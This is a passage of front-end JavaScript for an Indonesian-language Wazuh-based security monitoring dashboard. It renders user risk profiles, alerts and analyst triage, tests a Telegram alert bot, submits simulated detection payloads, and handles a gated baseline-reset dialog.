  if (uTbody) {
    uTbody.innerHTML = "";
    if (users.length === 0) {
      uTbody.innerHTML = `<tr><td colspan="5" class="text-center text-slate-500 py-6">Belum ada profil akun aktif untuk filter terpilih.</td></tr>`;
    } else {
      users.forEach(u => {
        const aid = u.agent_id || u.host_assigned || "WIN-SIM-VM01";
        const seedBadge = aid === "WIN-SIM-VM01"
          ? `<span class="text-[10px] text-slate-400">(${escapeHtml(aid)} · Seed)</span>`
          : `<span class="text-[10px] text-slate-500">(${escapeHtml(aid)})</span>`;
        const tr = document.createElement("tr");
        tr.innerHTML = `
          <td class="mono font-semibold link">
            <div>${escapeHtml(u.user_id)}</div>
            <div>${seedBadge}</div>
          </td>
          <td class="text-slate-600">${escapeHtml(u.profile_baseline)}</td>
          <td class="mono font-semibold text-slate-900">${Number(u.latest_risk_score).toFixed(2)}</td>
          <td><span class="${sevBadgeClass(u.account_status)}">${escapeHtml(u.account_status)}</span></td>
          <td class="mono text-right text-slate-500">${u.escalated_count} / ${u.total_evaluations}</td>
        `;
        tr.addEventListener("click", () => openLatestForUser(u));
        uTbody.appendChild(tr);
      });
    }
  }

  const aStream = document.getElementById("alerts-stream");
  if (aStream) {
    const alerts = (currentRecentAlerts || []).filter(a => {
      const aid = a.agent_id || "WIN-SIM-VM01";
      const isSeed = Number(a.is_baseline_seed || 0) === 1 || aid === "WIN-SIM-VM01";
      if (hideSeed && isSeed) return false;
      if (agentFilter !== "ALL" && aid !== agentFilter) return false;
      if (userFilter !== "ALL" && a.user_id !== userFilter) return false;
      return true;
    });
    aStream.innerHTML = "";
    if (alerts.length === 0) {
      aStream.innerHTML = `<tr><td colspan="5" class="text-center text-slate-500 py-6">Belum ada peringatan eskalasi aktif.</td></tr>`;
    } else {
      alerts.forEach(a => {
        const tr = document.createElement("tr");
        const triage = a.triage_status || "OPEN";
        const triageCls =
          triage === "CONFIRMED_COMPROMISE" || triage === "CONFIRMED_TRUE" ? "sev sev-critical" :
          triage === "INVESTIGATING" ? "sev sev-warning" :
          triage === "FALSE_POSITIVE" ? "sev sev-normal" : "sev sev-notice";
        const aid = a.agent_id || "-";

        tr.innerHTML = `
          <td class="mono font-semibold link">
            <div>#${a.alert_id} ${escapeHtml(a.user_id)}</div>
            <div class="text-[10px] font-normal text-slate-500">${escapeHtml(aid)}</div>
          </td>
          <td><span class="${sevBadgeClass(a.severity_level)}">${escapeHtml(a.severity_level)}</span></td>
          <td class="mono font-semibold text-slate-900">${Number(a.risk_score).toFixed(2)}</td>
          <td><span class="${triageCls}">${escapeHtml(triage)}</span></td>
          <td class="mono text-xs text-slate-500">${escapeHtml(a.delivery_status || "LOGGED")}</td>
        `;
        tr.addEventListener("click", () => {
          const match = currentTimelineItems.find(it => it.evaluation_id === a.evaluation_id);
          if (match) {
            openFlyout({
              ...match,
              latest_alert_id: a.alert_id,
              alert_triage_status: a.triage_status,
              alert_analyst_notes: a.analyst_notes,
            });
          } else {
            openLatestForUser({ user_id: a.user_id, agent_id: a.agent_id });
          }
        });
        aStream.appendChild(tr);
      });
    }
  }
}

async function fetchUsersAndAlerts() {
  try {
    const [uRes, aRes] = await Promise.all([
      apiFetch(`${API_BASE}/users/profiles`),
      apiFetch(`${API_BASE}/alerts/recent?limit=30`)
    ]);
    if (!uRes.ok || !aRes.ok) return;
    const uData = await uRes.json();
    const aData = await aRes.json();

    currentUsersProfiles = uData.users || [];
    currentRecentAlerts = aData.alerts || [];
    renderUsersAndAlerts();
  } catch (e) {
    console.error("Failed fetching users/alerts:", e);
  }
}

async function refreshAll() {
  const tasks = [fetchHealth(), fetchTimeline(), fetchUsersAndAlerts()];
  if (!benchmarkLoaded) tasks.push(fetchModelsComparison());
  const fleetView = document.getElementById("view-fleet");
  const isFleetVisible = fleetView && !fleetView.classList.contains("hidden");
  if (isFleetVisible && !fleetSyncInFlight && (Date.now() - lastWazuhLiveSyncAt) >= liveSyncIntervalMs) {
    tasks.push(fetchAgentFleet(true, { silent: true }));
  }
  const resView = document.getElementById("view-resources");
  if (resView && !resView.classList.contains("hidden") && (Date.now() - lastResourcesFetchAt) >= liveSyncIntervalMs) {
    tasks.push(loadSystemResources(true));
  }
  await Promise.all(tasks);
}

// ============================================================================
// 7. ACTIONS: TEST TELEGRAM, SUBMIT SIMULATOR & RESET DB MODAL
// ============================================================================
async function testTelegramIntegration() {
  const btn = document.getElementById("btn-test-tg");
  if (!btn) return;
  const labelSpan = btn.querySelector("span");
  btn.disabled = true;
  if (labelSpan) labelSpan.textContent = "Menguji...";
  else btn.textContent = "Menguji...";

  try {
    const res = await fetch(`${API_BASE}/integrations/telegram/test`, {
      method: "POST",
      headers: authHeaders({ "Content-Type": "application/json" }),
      body: JSON.stringify({
        message: "[UEBA · Wazuh] Uji konektivitas Bot Telegram dari Web Dashboard SOC berhasil."
      })
    });
    const data = await res.json();
    if (!res.ok) {
      throw new Error(`HTTP ${res.status}: ${data.detail || "Permintaan ditolak"}`);
    }
    if (data.delivery_status === "SENT") {
      showToast("Pesan uji berhasil dikirim ke Telegram Bot SOC.", "success");
    } else {
      showToast(data.detail || "Telegram fallback offline aktif.", "warn");
    }
    await fetchHealth();
  } catch (e) {
    showToast(`Gagal menguji Telegram: ${e.message}`, "error");
  } finally {
    btn.disabled = false;
    if (labelSpan) labelSpan.textContent = "Uji Telegram";
    else btn.textContent = "Uji Telegram";
  }
}

function describeActiveGateRule(sIF, sXGB, sEns, src, ensObj = {}) {
  const srcUp = String(src || "").toUpperCase();
  if (srcUp.includes("COLD_START") || srcUp.includes("PROFILING")) {
    const hiCols = (ensObj.high_impact_features_triggered || []).join(", ") || "tidak ada deviasi High-Impact";
    const isGuard = srcUp.includes("COLD_START");
    return {
      title: isGuard
        ? `Cold-Start Guard Aktif — Rule + MITRE 18F (${src})`
        : `Cold-Start Profiling Ingestion — Aman < 65.0 (${src})`,
      formula: isGuard
        ? `Skor proxy heuristik ${sEns.toFixed(2)} (Model ML 18F belum aktif · bukan rumus 0.65×IF+0.35×XGB · Pemicu High-Impact: ${hiCols})`
        : `Skor wajar ${sEns.toFixed(2)} (Baseline PROFILING · High-Impact: ${hiCols} · Dihitung sebagai clean window bila tidak dikarantina)`
    };
  }
  if (src === "BENIGN_BEHAVIOR_DRIFT (Low Security Impact)" || ensObj.benign_guard_active) {
    const rawPreDamp = sIF >= 65.0 ? (0.65 * sIF + 0.35 * sXGB) : (0.50 * sIF + 0.50 * sXGB);
    return {
      title: `Opsi 1 Aktif — Impact-Aware Benign Guard (${src})`,
      formula: `min(${rawPreDamp.toFixed(2)}, 55.0) = ${sEns.toFixed(2)} (Diredam ke NORMAL < 65.0 karena 0 fitur High-Impact Z > 3.0 & 0 teknik MITRE)`
    };
  }
  if (sXGB >= 50.0 && sIF >= 78.5) {
    return {
      title: `Kondisi 1 — Convergent Threat Reinforcement (${src})`,
      formula: `0.75 × max(${sXGB.toFixed(2)}, ${sIF.toFixed(2)}) + 0.25 × min(${sXGB.toFixed(2)}, ${sIF.toFixed(2)}) = ${sEns.toFixed(2)}`
    };
  }
  if (sXGB >= 50.0) {
    return {
      title: `Kondisi 2 — Known Attack Signature Domination (${src})`,
      formula: `(0.85 × ${sXGB.toFixed(2)}) + (0.15 × ${sIF.toFixed(2)}) = ${sEns.toFixed(2)}`
    };
  }
  if (sIF >= 78.5) {
    const hiCols = (ensObj.high_impact_features_triggered || []).join(", ") || "MITRE indicator";
    return {
      title: `Kondisi 3 — Novel / Zero-Day Anomaly Fallback (${src})`,
      formula: `(0.65 × ${sIF.toFixed(2)}) + (0.35 × ${sXGB.toFixed(2)}) = ${sEns.toFixed(2)} [High-Impact Z>3: ${hiCols} · Lanjut ke Opsi 3 Triage bila berizin]`
    };
  }
  if (sIF >= 65.0) {
    const hiCols = (ensObj.high_impact_features_triggered || []).join(", ") || "MITRE indicator";
    return {
      title: `Kondisi 4 — Transitional / Early Notice Zone (${src})`,
      formula: `(0.65 × ${sIF.toFixed(2)}) + (0.35 × ${sXGB.toFixed(2)}) = ${sEns.toFixed(2)} [High-Impact Z>3: ${hiCols} · Lanjut ke Opsi 3 Triage bila berizin]`
    };
  }
  return {
    title: `Kondisi 5 — Normal Baseline Zone (${src})`,
    formula: `(0.50 × ${sIF.toFixed(2)}) + (0.50 × ${sXGB.toFixed(2)}) = ${sEns.toFixed(2)}`
  };
}

async function submitSimulatorPayload() {
  const btn = document.getElementById("btn-submit-eval");
  btn.disabled = true;
  btn.textContent = "Mengevaluasi...";

  try {
    const cfg = getActiveSimConfig();
    recalculateSimulatorRatios();
    const features = {};
    cfg.meta.forEach(f => {
      const val = parseSimFloat(document.getElementById(`feat-${f.key}`)?.value, 0);
      features[f.key] = val;
    });

    // Fallback Auto-Synthesizer jika kolom command line dikosongkan
    let cmdRaw = (document.getElementById("inp-cmdline")?.value || "").trim();
    let rulesRaw = (document.getElementById("inp-rules")?.value || "").trim();
    if (!cmdRaw) {
      const synth = synthesizeCommandLineFromFeatures();
      cmdRaw = synth.cmdline;
      document.getElementById("inp-cmdline").value = cmdRaw;
      if (!rulesRaw) {
        rulesRaw = synth.rules.join(", ");
        document.getElementById("inp-rules").value = rulesRaw;
      }
    }

    const cmdList = cmdRaw.split(/\n|\s*\|\s*/).map(s => s.trim()).filter(Boolean);
    const rulesList = rulesRaw.split(",").map(s => s.trim()).filter(Boolean);

    const nowIso = new Date().toISOString();
    const payload = {
      user_id: document.getElementById("inp-user-id").value,
      profile_baseline: document.getElementById("inp-profile").value,
      host: "WIN-SIM-VM01",
      agent_id: "WIN-SIM-VM01",
      os_type: cfg.osType,
      feature_schema: cfg.featureSchema,
      window_start: nowIso,
      window_end: nowIso,
      features,
      forensic_evidence: {
        sample_command_lines: cmdList,
        triggered_wazuh_rules: rulesList
      },
      trigger_alert: document.getElementById("inp-trigger-tg").value === "true"
    };

    const res = await fetch(`${API_BASE}/detect/evaluate`, {
      method: "POST",
      headers: authHeaders({ "Content-Type": "application/json" }),
      body: JSON.stringify(payload)
    });
    const data = await res.json();
    if (!res.ok) {
      throw new Error(`HTTP ${res.status}: ${data.detail || "Evaluasi ditolak"}`);
    }

    const box = document.getElementById("tester-result-box");
    const badge = document.getElementById("tester-verdict-badge");
    const pre = document.getElementById("tester-result-json");
    box.classList.remove("hidden");

    const mp = data.model_predictions || {};
    const ifP = mp.isolation_forest || {};
    const xgbP = mp.xgboost || {};
    const ens = mp.hybrid_ensemble || {};
    const sev = ens.severity || "NORMAL";
    const sIF = Number(ifP.risk_score ?? 0);
    const sXGB = Number(xgbP.risk_score ?? 0);
    const sEns = Number(ens.combined_risk_score ?? 0);

    badge.className = sevBadgeClass(sev);
    badge.textContent = `${sev} · ${sEns.toFixed(2)}`;

    const gateInfo = describeActiveGateRule(sIF, sXGB, sEns, ens.detection_source || "", ens);
    document.getElementById("sim-gate-badge").textContent = gateInfo.title;
    document.getElementById("sim-gate-formula").textContent = `Rumus aktif: ${gateInfo.formula}`;

    const simCtxEl = document.getElementById("sim-context-badges");
    if (simCtxEl) {
      simCtxEl.innerHTML = "";
      const schemaSp = document.createElement("span");
      schemaSp.className = "mono text-[11px] px-2.5 py-0.5 rounded-full bg-slate-100 border border-slate-200 text-slate-700";
      schemaSp.textContent = `${cfg.osType.toUpperCase()} · ${cfg.featureSchema}`;
      simCtxEl.appendChild(schemaSp);
      const mitreArr = data.mitre_techniques || [];
      const cfSim = data.context_flags || {};
      const feSim = data.forensic_evidence || {};
      if (mitreArr.length > 0) {
        mitreArr.forEach(m => {
          const sp = document.createElement("span");
          sp.className = "mono text-[11px] px-2.5 py-0.5 rounded-full bg-blue-50 border border-blue-200 text-blue-700";
          sp.textContent = `${m.technique_id} · ${m.name}`;
          simCtxEl.appendChild(sp);
        });
      } else if (sev !== "NORMAL" || sEns >= 65.0 || ens.benign_guard_active) {
        const sp = document.createElement("span");
        sp.className = "mono text-[11px] px-2.5 py-0.5 rounded-full bg-amber-50 border border-amber-200 text-amber-800";
        sp.textContent = "STATISTICAL / BEHAVIORAL DEVIATION (0 MITRE Signature)";
        simCtxEl.appendChild(sp);
      } else {
        const sp = document.createElement("span");
        sp.className = "mono text-[11px] px-2.5 py-0.5 rounded-full bg-slate-100 border border-slate-200 text-slate-500";
        sp.textContent = "NO MITRE SIGNATURE (BASELINE NORMAL)";
        simCtxEl.appendChild(sp);
      }
      if (cfSim.low_volume_ratio_context) {
        const lv = document.createElement("span");
        lv.className = "mono text-[11px] px-2.5 py-0.5 rounded-full bg-blue-50 border border-blue-200 text-blue-700";
        lv.textContent = `LOW-VOLUME RATIO CONTEXT (total_events=${cfSim.total_events} ≤ ${cfSim.low_volume_threshold})`;
        simCtxEl.appendChild(lv);
      }
      if (feSim.credentials_redacted) {
        const cr = document.createElement("span");
        cr.className = "mono text-[11px] px-2.5 py-0.5 rounded-full bg-emerald-50 border border-emerald-200 text-emerald-700";
        cr.textContent = "CREDENTIALS REDACTED";
        simCtxEl.appendChild(cr);
      }
    }

    // 3-Model Normalcy Threshold Cards
    document.getElementById("sim-if-score").textContent = `${sIF.toFixed(2)} / 100 (raw=${ifP.raw_score ?? "-"})`;
    const ifSt = document.getElementById("sim-if-status");
    ifSt.className = `${sevBadgeClass(ifP.severity)} text-[11px]`;
    ifSt.textContent = ifP.mode === "COLD_START_PROFILING_PROXY"
      ? `COLD-START PROXY (${ifP.threshold_crossed || sev})`
      : sIF >= 78.5 ? `ANOMALI (${ifP.threshold_crossed})` : sIF >= 65.0 ? "NOTICE (P90)" : "WAJAR (<65.0)";

    document.getElementById("sim-xgb-score").textContent = `${sXGB.toFixed(2)} / 100`;
    const xgbSt = document.getElementById("sim-xgb-status");
    if (xgbP.decision_boundary === "NOT_TRAINED_YET") {
      xgbSt.className = "sev sev-normal text-[11px]";
      xgbSt.textContent = "PROFILING (BELUM DILATIH)";
    } else if (xgbP.decision_boundary === "COLD_START_GUARD") {
      xgbSt.className = `${sevBadgeClass(xgbP.severity)} text-[11px]`;
      xgbSt.textContent = "COLD-START MITRE RULE";
    } else {
      xgbSt.className = sXGB > 50.0 ? (sXGB >= 80.0 ? "sev sev-critical text-[11px]" : "sev sev-warning text-[11px]") : "sev sev-normal text-[11px]";
      xgbSt.textContent = sXGB >= 80.0 ? "CRITICAL SIGNATURE (>=80)" : sXGB > 50.0 ? "ATTACK SIGNATURE (>50)" : "WAJAR (<=50.0)";
    }

    document.getElementById("sim-ens-score").textContent = `${sEns.toFixed(2)} / 100`;
    const ensSt = document.getElementById("sim-ens-status");
    ensSt.className = `${sevBadgeClass(sev)} text-[11px]`;
    ensSt.textContent = sev;

    // Baseline Median vs Simulated Value Table
    document.getElementById("sim-mad-profile-label").textContent = `Profile: ${payload.profile_baseline} · ${cfg.osType.toUpperCase()} (${cfg.featureSchema})`;
    const madTbody = document.getElementById("sim-mad-tbody");
    if (madTbody) {
      madTbody.innerHTML = "";
      (data.explainability_mad || []).forEach(m => {
        const tr = document.createElement("tr");
        const tierLabel = m.impact_tier ? ` <span class="text-[10px] px-2 py-0.5 rounded-full bg-slate-100 border border-slate-200 text-slate-600">${escapeHtml(m.impact_tier)}</span>` : "";
        tr.innerHTML = `
          <td class="font-semibold text-slate-900">${escapeHtml(m.feature)}</td>
          <td class="text-slate-600">${escapeHtml(m.category)}${tierLabel}</td>
          <td class="text-blue-600 font-semibold">${escapeHtml(m.observed_value)}</td>
          <td class="text-slate-500">${escapeHtml(m.profile_median)}</td>
          <td class="text-orange-700 font-semibold">Z = ${Number(m.robust_z_score).toFixed(2)}</td>
          <td class="font-sans text-slate-700">${escapeHtml(m.reason)}</td>
        `;
        madTbody.appendChild(tr);
      });
    }

    pre.textContent = JSON.stringify(data, null, 2);

    showToast(`Evaluasi selesai: ${payload.user_id} → ${sev} (${sEns.toFixed(2)})`, sev === "NORMAL" ? "success" : "warn");
    await refreshAll();
  } catch (e) {
    showToast(`Gagal mengirim evaluasi ke API: ${e.message}`, "error");
  } finally {
    btn.disabled = false;
    btn.textContent = "Jalankan Evaluasi";
  }
}

async function saveAlertTriage() {
  if (!selectedEvalItem || !selectedEvalItem.evaluation_id) return;
  const evalId = selectedEvalItem.evaluation_id;
  const statusVal = document.getElementById("triage-status").value;
  const notesVal = document.getElementById("triage-notes").value;
  const btn = document.getElementById("btn-save-triage");
  btn.disabled = true;
  btn.textContent = "Menyimpan...";

  try {
    const res = await fetch(`${API_BASE}/events/${encodeURIComponent(evalId)}/triage`, {
      method: "PATCH",
      headers: authHeaders({ "Content-Type": "application/json" }),
      body: JSON.stringify({
        triage_status: statusVal,
        analyst_notes: notesVal,
        reviewed_by: "SOC_Analyst_Web"
      }),
    });
    const data = await res.json();
    if (!res.ok) {
      throw new Error(`HTTP ${res.status}: ${data.detail || "Verifikasi ditolak"}`);
    }
    const ev = data.event || {};
    selectedEvalItem.triage_status = ev.triage_status || statusVal;
    selectedEvalItem.analyst_notes = ev.analyst_notes ?? notesVal;
    selectedEvalItem.reviewed_by = ev.reviewed_by || "SOC_Analyst_Web";
    selectedEvalItem.reviewed_at = ev.reviewed_at || new Date().toISOString();
    populateFlyout(selectedEvalItem);
    showToast(`Status verifikasi ${evalId} disimpan sebagai ${statusVal}.`, "success");
    await refreshAll();
  } catch (e) {
    showToast(`Gagal menyimpan verifikasi: ${e.message}`, "error");
  } finally {
    btn.disabled = false;
    btn.textContent = "Simpan Status Verifikasi";
  }
}

function computeExpectedResetPhrase() {
  const scope = document.getElementById("reset-scope-select")?.value || "agent_specific";
  if (scope === "simulation_only") return "RESET SIMULASI";
  if (scope === "agent_specific") {
    const aid = (document.getElementById("reset-agent-select")?.value || "").trim();
    return aid ? `RESET ${aid}` : "RESET AGENT";
  }
  return "RESET FULL BASELINE";
}

function updateResetModalState() {
  const scopeSel = document.getElementById("reset-scope-select");
  const agentWrap = document.getElementById("reset-agent-wrap");
  const agentSel = document.getElementById("reset-agent-select");
  const colWrap = document.getElementById("reset-collector-wrap");
  const descEl = document.getElementById("reset-scope-desc");
  const phraseLbl = document.getElementById("reset-expected-phrase");
  const phraseInp = document.getElementById("reset-confirm-phrase");
  const passInp = document.getElementById("reset-admin-password");
  const submitBtn = document.getElementById("btn-confirm-reset");
  if (!scopeSel || !submitBtn) return;

  const scope = scopeSel.value;
  if (agentWrap) agentWrap.classList.toggle("hidden", scope !== "agent_specific");
  if (colWrap) colWrap.classList.toggle("hidden", scope === "simulation_only");

  const expected = computeExpectedResetPhrase();
  if (phraseLbl) phraseLbl.textContent = expected;
  if (phraseInp) phraseInp.placeholder = `Ketik: ${expected}`;

  if (descEl) {
    if (scope === "agent_specific") {
      const aid = (agentSel?.value || "").trim() || "--";
      descEl.innerHTML = `Menghapus riwayat evaluasi, alert, snapshot, dan profil akun khusus agent <strong class="mono">${escapeHtml(aid)}</strong> lalu mengembalikan status baseline-nya ke <strong>NEW</strong>. Baseline <span class="mono">WIN-SIM-VM01</span> tetap utuh.`;
    } else if (scope === "simulation_only") {
      descEl.innerHTML = `Menghapus hanya hasil uji manual Simulator Payload (non-seed) pada <span class="mono font-semibold">WIN-SIM-VM01</span> tanpa menyentuh agent live maupun 75 window baseline.`;
    } else {
      descEl.innerHTML = `<strong class="text-red-800">Peringatan Penuh:</strong> Seluruh riwayat evaluasi, alert insiden, &amp; baseline multi-hari semua agent live akan dihapus dan dipulihkan ke <strong>75 jendela baseline</strong> (<span class="mono">user_01 – user_05</span>).`;
    }
  }

  const hasTarget = scope !== "agent_specific" || Boolean((agentSel?.value || "").trim());
  const phraseMatch = (phraseInp?.value || "").trim() === expected;
  const hasPass = (passInp?.value || "").trim().length >= 4;
  submitBtn.disabled = !(hasTarget && phraseMatch && hasPass);
}

function openResetModal() {
  if (!isSuperAdmin()) {
    showToast("Operasi Reset Baseline hanya diizinkan untuk peran super_admin.", "warn");
    return;
  }
  const modal = document.getElementById("confirm-modal");
  if (!modal) return;

  const scopeSel = document.getElementById("reset-scope-select");
  const agentSel = document.getElementById("reset-agent-select");
  const phraseInp = document.getElementById("reset-confirm-phrase");
  const passInp = document.getElementById("reset-admin-password");
  const errBox = document.getElementById("reset-error-box");
  const colChk = document.getElementById("reset-collector-cursor");

  if (errBox) {
    errBox.textContent = "";
    errBox.classList.add("hidden");
  }
  if (phraseInp) phraseInp.value = "";
  if (passInp) passInp.value = "";
  if (colChk) colChk.checked = true;

  if (agentSel) {
    agentSel.innerHTML = "";
    const liveAgents = (currentFleetAgents || []).filter(a => a.agent_id && a.agent_id !== "WIN-SIM-VM01");
    if (liveAgents.length === 0) {
      const opt = document.createElement("option");
      opt.value = "";
      opt.textContent = "-- Tidak ada agent live terdaftar --";
      agentSel.appendChild(opt);
    } else {
      liveAgents.forEach(a => {
        const opt = document.createElement("option");
        opt.value = a.agent_id;
        opt.textContent = `${a.agent_id} (${String(a.os_type || "linux").toUpperCase()} · ${a.baseline_status || "NEW"})`;
        agentSel.appendChild(opt);
      });
      if (selectedFleetAgentId && liveAgents.some(a => a.agent_id === selectedFleetAgentId)) {
        agentSel.value = selectedFleetAgentId;
      }
    }
    if (scopeSel && liveAgents.length === 0 && scopeSel.value === "agent_specific") {
      scopeSel.value = "simulation_only";
    } else if (scopeSel && liveAgents.length > 0 && !scopeSel.dataset.touched) {
      scopeSel.value = "agent_specific";
    }
  }

  updateResetModalState();
  modal.classList.remove("hidden");
  modal.classList.add("flex");
}

function closeResetModal() {
  const modal = document.getElementById("confirm-modal");
  if (!modal) return;
  const passInp = document.getElementById("reset-admin-password");
  const phraseInp = document.getElementById("reset-confirm-phrase");
  if (passInp) passInp.value = "";
  if (phraseInp) phraseInp.value = "";
  modal.classList.add("hidden");
  modal.classList.remove("flex");
}

async function confirmResetDatabase(evt) {
  if (evt) evt.preventDefault();
  const confirmBtn = document.getElementById("btn-confirm-reset");
  const errBox = document.getElementById("reset-error-box");
  const scope = document.getElementById("reset-scope-select")?.value || "agent_specific";
  const agentId = scope === "agent_specific" ? (document.getElementById("reset-agent-select")?.value || "").trim() : null;
  const adminPassword = document.getElementById("reset-admin-password")?.value || "";
  const confirmationPhrase = (document.getElementById("reset-confirm-phrase")?.value || "").trim();
  const resetCollectorCursor = Boolean(document.getElementById("reset-collector-cursor")?.checked);

  if (errBox) {
    errBox.textContent = "";
    errBox.classList.add("hidden");
  }
  if (confirmBtn) {
    confirmBtn.disabled = true;
    confirmBtn.textContent = "Memverifikasi & Mereset...";
  }
  try {
    const res = await fetch(`${API_BASE}/system/reset`, {
      method: "POST",
      headers: authHeaders({ "Content-Type": "application/json" }),
      body: JSON.stringify({
        scope,
        agent_id: agentId,
        confirmation_phrase: confirmationPhrase,
        admin_password: adminPassword,
        reset_collector_cursor: resetCollectorCursor,
      }),
    });
    const data = await res.json();
    if (!res.ok) {
      throw new Error(data.detail || `HTTP ${res.status}`);
    }
    selectedEvalItem = null;
    selectedEvalId = null;
    lastTimelineSig = "";
    lastSeveritySig = "";
    closeFlyout();
    closeResetModal();
    await Promise.all([fetchAgentFleet(true, { silent: true }), refreshAll()]);
    applyAllFiltersAndRedraw(true);
    const okMsg = scope === "agent_specific"
      ? `Baseline agent ${agentId} berhasil direset ke NEW (${data.deleted_evaluations ?? 0} evaluasi, ${data.deleted_alerts ?? 0} alert dihapus).`
      : scope === "simulation_only"
        ? `Simulasi non-seed WIN-SIM-VM01 dibersihkan (${data.deleted_evaluations ?? 0} evaluasi dihapus).`
        : `Database dipulihkan penuh ke ${data.baseline_windows_restored ?? 75} window baseline.`;
    showToast(okMsg, "success");
  } catch (e) {
    if (errBox) {
      errBox.textContent = e.message || "Verifikasi atau operasi reset gagal.";
      errBox.classList.remove("hidden");
    }
    showToast(`Reset ditolak: ${e.message}`, "error");
  } finally {
    if (confirmBtn) {
      confirmBtn.textContent = "Verifikasi & Reset Baseline";
    }
    updateResetModalState();
  }
}

// ============================================================================
// 8. MULTI-AGENT FLEET DRILL-DOWN 3 TINGKAT & DEPLOY NEW AGENT WIZARD (TAHAP 2)
// ============================================================================
function isSecurityBucketUser(uOrId) {
  const uid = String(typeof uOrId === "object" && uOrId !== null ? uOrId.user_id : uOrId || "").trim().toLowerCase();
  return Boolean(typeof uOrId === "object" && uOrId?.is_security_bucket) || uid === "__unauthenticated_ssh__" || uid === "__unauthenticated_win__";
}

function baselineBadgeHtml(status) {
  const s = String(status || "NEW").toUpperCase();
  if (s === "DRIFT_DETECTED") return `<span class="sev sev-critical">DRIFT_DETECTED</span>`;
  if (s === "MATURE") return `<span class="sev sev-normal">MATURE</span>`;
  if (s === "PROFILING") return `<span class="sev sev-notice">PROFILING</span>`;
  return `<span class="sev border-slate-200 text-slate-600 bg-slate-100">NEW</span>`;
}

function isDummyOrSeedAgent(ag) {
  if (!ag) return true;
  const src = String(ag.agent_source || "").trim().toLowerCase();
  if (src === "simulator_seed" || src === "deploy_pending") return true;
  const hasKeepalive = Boolean(ag.last_keepalive && String(ag.last_keepalive).trim());
  if (!hasKeepalive) {
    const aid = String(ag.agent_id || "").trim();
    const ip = String(ag.ip_address || "").trim();
    if (aid === "WIN-SIM-VM01" || aid === "LIN-NEW-02") return true;
    if (aid === "LIN-AZURE-01" && ip === "100.64.0.11") return true;
  }
  return false;
}

function resolveEffectiveWazuhStatus(agOrStatus) {
  const isObj = typeof agOrStatus === "object" && agOrStatus !== null;
  const rawStatus = isObj ? agOrStatus.wazuh_status : agOrStatus;
  let s = String(rawStatus || "disconnected").trim().toLowerCase() || "disconnected";
  if (!isObj) return s;

  const hasKeepalive = Boolean(agOrStatus.last_keepalive && String(agOrStatus.last_keepalive).trim());
  if (s === "active" && !hasKeepalive) return "never_connected";
  if (s === "active" && agOrStatus.is_online === false) return "disconnected";
  if (s === "active" && agOrStatus.keepalive_age_seconds != null && Number(agOrStatus.keepalive_age_seconds) > 90) {
    return "disconnected";
  }
  return s;
}

function isAgentOnline(agOrStatus) {
  return resolveEffectiveWazuhStatus(agOrStatus) === "active";
}

function wazuhStatusBadgeHtml(agOrStatus) {
  const s = resolveEffectiveWazuhStatus(agOrStatus);

  if (s === "active") {
    return `<span class="sev sev-normal"><span class="w-2 h-2 rounded-full bg-emerald-500"></span>ON · Active</span>`;
  }
  if (s === "disconnected") {
    return `<span class="sev sev-critical"><span class="w-2 h-2 rounded-full bg-red-500"></span>OFF · Disconnected</span>`;
  }
  if (s === "pending") {
    return `<span class="sev sev-notice"><span class="w-2 h-2 rounded-full bg-amber-500"></span>OFF · Pending</span>`;
  }
  if (s === "never_connected") {
    return `<span class="sev border-slate-300 text-slate-600 bg-slate-100"><span class="w-2 h-2 rounded-full bg-slate-400"></span>OFF · Never Connected</span>`;
  }
  return `<span class="sev border-slate-300 text-slate-600 bg-slate-100"><span class="w-2 h-2 rounded-full bg-slate-400"></span>OFF · ${escapeHtml(s)}</span>`;
}

const OS_LOGOS_SVG = {
  windows: `<svg class="w-full h-full" viewBox="0 0 24 24" fill="currentColor" aria-hidden="true"><rect x="3" y="3" width="8.5" height="8.5" rx="1"/><rect x="12.5" y="3" width="8.5" height="8.5" rx="1"/><rect x="3" y="12.5" width="8.5" height="8.5" rx="1"/><rect x="12.5" y="12.5" width="8.5" height="8.5" rx="1"/></svg>`,
  linux: `<svg class="w-full h-full" viewBox="0 0 24 24" fill="none" aria-hidden="true"><path fill="#1e293b" d="M12 2c-2.6 0-4.3 1.7-4.3 4.3 0 1 .25 1.85.55 2.55C6.35 10.75 4.9 13.3 4.75 15.65c-.08 1 .52 1.75 1.35 1.75.52 0 1.02-.32 1.4-.92.68 2.15 2.4 3.52 4.5 3.52s3.82-1.37 4.5-3.52c.38.6.88.92 1.4.92.83 0 1.43-.75 1.35-1.75C19.1 13.3 17.65 10.75 15.75 8.85c.3-.7.55-1.55.55-2.55C16.3 3.7 14.6 2 12 2z"/><ellipse cx="12" cy="14.5" rx="3.45" ry="4.3" fill="#ffffff"/><circle cx="10.45" cy="5.55" r="1.15" fill="#ffffff"/><circle cx="13.55" cy="5.55" r="1.15" fill="#ffffff"/><circle cx="10.6" cy="5.6" r="0.55" fill="#0f172a"/><circle cx="13.4" cy="5.6" r="0.55" fill="#0f172a"/><path fill="#f59e0b" d="M10.35 7.15c1.1-.55 2.2-.55 3.3 0l-1.65 1.75-1.65-1.75z"/><ellipse cx="9.1" cy="20.4" rx="2.15" ry="1.05" fill="#f59e0b"/><ellipse cx="14.9" cy="20.4" rx="2.15" ry="1.05" fill="#f59e0b"/></svg>`,
  macos: `<svg class="w-full h-full" viewBox="0 0 24 24" fill="currentColor" aria-hidden="true"><path d="M16.36 12.7c-.02-2.2 1.8-3.26 1.88-3.31-1.03-1.5-2.62-1.7-3.18-1.73-1.34-.14-2.64.8-3.32.8-.69 0-1.74-.78-2.87-.76-1.46.02-2.82.85-3.57 2.16-1.54 2.66-.4 6.59 1.09 8.75.74 1.06 1.6 2.24 2.74 2.2 1.11-.04 1.53-.71 2.86-.71 1.33 0 1.71.71 2.87.68 1.19-.02 1.94-1.07 2.66-2.14.85-1.23 1.19-2.43 1.21-2.49-.03-.01-2.35-.9-2.37-3.46zM14.18 6.24c.6-.74 1.01-1.75.9-2.77-.87.04-1.94.58-2.56 1.31-.55.64-1.04 1.68-.91 2.67.97.08 1.97-.48 2.57-1.21z"/></svg>`
};

function osBadgeHtml(osType) {
  const os = String(osType || "").toLowerCase();
  if (os === "linux") {
    return `<span class="mono inline-flex items-center gap-1.5 text-[11px] px-2.5 py-0.5 rounded-full bg-amber-50 border border-amber-200 text-amber-800 font-medium"><span class="w-3.5 h-3.5 inline-flex shrink-0">${OS_LOGOS_SVG.linux}</span>LINUX</span>`;
  }
  if (os === "macos") {
